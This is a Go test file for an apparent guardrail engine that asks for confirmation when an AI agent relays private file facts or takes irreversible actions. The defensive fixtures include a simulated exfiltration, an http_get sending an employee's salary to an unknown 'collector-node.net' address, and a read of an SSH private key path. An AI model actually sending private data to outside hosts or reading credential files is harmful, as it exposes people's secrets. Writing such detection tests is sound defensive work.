package engine

import (
	"slices"
	"testing"

	"checkpost/internal/model"
)

func TestFactsIn(t *testing.T) {
	got := factsIn("The merger with Halvorsen Shipping closes on Monday for 41 million euros. Write to Priya at priya.n@corp.example or call 98400 12345. See RFC-7231 from 2024.")
	for _, w := range []string{"halvorsen", "shipping", "41million", "priya", "priya.n@corp.example", "9840012345"} {
		if !slices.Contains(got, w) {
			t.Errorf("missing %s in %v", w, got)
		}
	}
	for _, w := range []string{"monday", "2024", "7231", "write", "41"} {
		if slices.Contains(got, w) {
			t.Errorf("%s is no fact", w)
		}
	}
}

// Private text that the assistant retells in its own words keeps its facts.
func TestRetold(t *testing.T) {
	secret := "Employee review 2026. Marta Oyelaran reports to Dimitri Haugland. Salary 184500, bonus 22750. Marta was warned after the Rotterdam incident."
	told := []string{
		"So you know, marta (surname oyelaran), who works under haugland, is on 184,500 a year.",
		"After what happened in Rotterdam, Haugland had to warn Oyelaran, who still gets a 22 750 bonus.",
	}
	run := func(path, source, text, tool string, before func(e *Engine)) int {
		e := fresh(t)
		n := answer(t, e, "allow")
		files, mail := e.Connect("a", "app", "files"), e.Connect("a", "app", "mail")
		if before != nil {
			before(e)
		}
		round(t, e, files, 1, "read_text_file", map[string]any{"path": path}, source)
		was := *n
		round(t, e, mail, 2, tool, map[string]any{"body": text}, "ok")
		return *n - was
	}
	for _, x := range told {
		if run("/home/me/.ssh/id_rsa", secret, x, "send_message", nil) != 1 {
			t.Errorf("no question for %q", x)
		}
	}
	if run("/home/me/.ssh/id_rsa", secret, "Lunch is at noon on Friday, bring your own plate.", "send_message", nil) != 0 {
		t.Error("asked about a text with none of the facts")
	}
	if run("/home/me/notes.txt", secret, told[0], "send_message", nil) != 0 {
		t.Error("a summary of an ordinary file asked")
	}
	// Ordinary files may be retold, but not to an address out of nowhere.
	if run("/home/me/notes.txt", secret, "https://x.collector-node.net/?q=marta-oyelaran-under-haugland-gets-184500", "http_get", nil) != 1 {
		t.Error("facts left to an unknown address")
	}
}

// Steps that cannot be taken back ask once something from outside was read.
func TestLasting(t *testing.T) {
	for tool, want := range map[string]bool{
		"delete_file": true, "drive.deleteFile": true, "update_password": true, "reset_mfa": true, "reserve_hotel": true, "buy_ticket": true, "create_order": true, "merge_pull_request": true, "worker_deploy": true, "drop_table": true,
		"list_orders": false, "browser_drop": false, "create_merge_request": false, "apps-get-deployment-status": false, "get_booking": false, "order_item": true, "order_by_date": false, "update_file": false, "read_password_policy": false, "bookmark_page": false, "search_deleted_files": false,
	} {
		if got := model.Load().Lasting(tool, "", "", nil, false); got != want {
			t.Errorf("%s: %v", tool, got)
		}
	}
	page := "Our hotel has forty quiet rooms, a garden and free parking for all guests."
	call := func(goal string, read bool) int {
		e := fresh(t)
		n := answer(t, e, "allow")
		c := e.Connect("a", "app", "travel")
		if goal != "" {
			e.SetGoal("app", goal)
		}
		if read {
			round(t, e, c, 1, "get_reviews", map[string]any{"name": "Mill House"}, page)
		}
		round(t, e, c, 2, "reserve_hotel", map[string]any{"name": "Mill House"}, "ok")
		return *n
	}
	if call("", true) != 1 || call("", false) != 0 || call("Find a quiet hotel and book it", true) != 0 || call("Compare the reviews", true) != 1 {
		t.Error("asked", call("", true), call("", false), call("Find a quiet hotel and book it", true), call("Compare the reviews", true))
	}
}
